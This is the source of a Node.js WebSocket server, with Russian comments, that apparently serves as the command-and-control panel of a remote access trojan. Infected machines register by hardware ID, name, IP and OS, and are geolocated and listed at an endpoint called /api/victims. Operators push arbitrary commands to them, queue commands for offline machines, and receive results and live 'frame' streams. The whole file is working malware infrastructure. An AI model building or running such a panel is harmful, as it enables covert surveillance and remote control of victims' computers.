const express = require('express');
const http = require('http');
const WebSocket = require('ws');

const app = express();
const server = http.createServer(app);
const wss = new WebSocket.Server({ server, maxPayload: 10 * 1024 * 1024 });

app.use(express.static(__dirname));
app.use(express.json({ limit: '10mb' }));

const clients = new Map();      // hwid -> client
const watchers = new Map();     // hwid -> Set<ws>
let pending = [];

const OFFLINE_CHECK_MS = 500;
const OFFLINE_AFTER_MS = 1500;
const PENDING_TTL_MS   = 15000;

async function lookupCountry(ip) {
    if (!ip || ip === '0.0.0.0' || ip.startsWith('127.') ||
        ip.startsWith('192.168.') || ip.startsWith('10.') || ip.startsWith('172.')) {
        return { country: 'Local', code: '' };
    }
    try {
        const r = await fetch(`https://ipwho.is/${encodeURIComponent(ip)}`);
        if (!r.ok) return { country: 'N/A', code: '' };
        const j = await r.json();
        if (j.success === false) return { country: 'N/A', code: '' };
        return { country: j.country || 'N/A', code: (j.country_code || '').toLowerCase() };
    } catch { return { country: 'N/A', code: '' }; }
}

app.post('/api/register', async (req, res) => {
    const b = req.body || {};
    const hwid = b.hwid || b.uid;
    if (!hwid) return res.status(400).json({ error: 'hwid required' });

    let c = clients.get(hwid);
    if (c) {
        c.pcName = b.pcName || c.pcName;
        c.ip = b.ip || c.ip;
        c.publicIp = b.publicIp || c.publicIp;
        c.os = b.os || c.os;
        c.lastSeen = Date.now();
        c.status = 'online';
        if (!c.countryCode) {
            const geo = await lookupCountry(c.publicIp || c.ip);
            c.country = geo.country;
            c.countryCode = geo.code;
        }
    } else {
        const geo = await lookupCountry(b.publicIp || b.ip);
        clients.set(hwid, {
            hwid,
            pcName: b.pcName || 'Unknown',
            ip: b.ip || '0.0.0.0',
            publicIp: b.publicIp || '',
            os: b.os || 'N/A',
            country: geo.country,
            countryCode: geo.code,
            status: 'online',
            lastSeen: Date.now(),
            ws: null
        });
    }
    res.json({ ok: true });
});

app.get('/api/victims', (req, res) => {
    res.json([...clients.values()].map(c => ({
        hwid: c.hwid,
        pcName: c.pcName,
        ip: c.ip,
        publicIp: c.publicIp,
        os: c.os,
        country: c.country,
        countryCode: c.countryCode,
        status: c.status,
        lastSeen: c.lastSeen
    })));
});

// Проверка оффлайн: 0.5 сек × 3 (итого 1.5 сек без пинга → offline)
setInterval(() => {
    const now = Date.now();
    for (const c of clients.values()) {
        if (now - c.lastSeen > OFFLINE_AFTER_MS) c.status = 'offline';
        else c.status = 'online';
    }
    pending = pending.filter(p => now - p.ts < PENDING_TTL_MS);
}, OFFLINE_CHECK_MS);

wss.on('connection', (ws) => {
    ws.role = 'viewer';
    ws.hwid = null;

    ws.on('message', (data) => {
        let msg;
        try { msg = JSON.parse(data.toString()); } catch { return; }

        if (msg.type === 'register') {
            ws.role = 'client';
            ws.hwid = msg.hwid;
            const c = clients.get(ws.hwid);
            if (c) { c.ws = ws; c.status = 'online'; c.lastSeen = Date.now(); }
            ws.send(JSON.stringify({ type: 'registered', hwid: ws.hwid }));
            pending = pending.filter(p => {
                if (p.hwid === ws.hwid) {
                    ws.send(JSON.stringify({
                        type: 'command', id: p.id, cmd: p.cmd,
                        payload: p.payload, streamId: p.streamId
                    }));
                    return false;
                }
                return true;
            });
            return;
        }
        if (msg.type === 'ping') {
            const c = clients.get(msg.hwid);
            if (c) { c.lastSeen = Date.now(); c.status = 'online'; }
            return;
        }
        if (msg.type === 'watch') {
            ws.role = 'viewer'; ws.hwid = msg.hwid;
            if (!watchers.has(msg.hwid)) watchers.set(msg.hwid, new Set());
            watchers.get(msg.hwid).add(ws);
            return;
        }
        if (msg.type === 'unwatch') {
            if (ws.hwid && watchers.has(ws.hwid)) watchers.get(ws.hwid).delete(ws);
            ws.hwid = null; return;
        }
        if (ws.role === 'viewer' && msg.type === 'command') {
            const c = clients.get(msg.hwid);
            const cmd = { type: 'command', id: msg.id, cmd: msg.cmd, payload: msg.payload, streamId: msg.streamId };
            if (c && c.ws && c.ws.readyState === 1) c.ws.send(JSON.stringify(cmd));
            else pending.push({ hwid: msg.hwid, id: msg.id, cmd: msg.cmd, payload: msg.payload, streamId: msg.streamId, ts: Date.now() });
            return;
        }
        if (ws.role === 'client' && msg.type === 'result') {
            const set = watchers.get(ws.hwid);
            if (set) {
                const out = JSON.stringify({ type: 'result', id: msg.id, cmd: msg.cmd, data: msg.data });
                set.forEach(v => { if (v.readyState === 1) v.send(out); });
            }
            return;
        }
        if (ws.role === 'client' && msg.type === 'frame') {
            const set = watchers.get(ws.hwid);
            if (set) {
                const out = JSON.stringify({
                    type: 'frame', stream: msg.stream,
                    streamId: msg.streamId, data: msg.data
                });
                set.forEach(v => { if (v.readyState === 1) v.send(out); });
            }
            return;
        }
    });

    ws.on('close', () => {
        if (ws.role === 'client' && ws.hwid) {
            const c = clients.get(ws.hwid);
            if (c) { c.ws = null; c.status = 'offline'; }
        }
        if (ws.role === 'viewer' && ws.hwid && watchers.has(ws.hwid)) {
            watchers.get(ws.hwid).delete(ws);
        }
    });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => console.log(`Сервер запущен на порту ${PORT}`));
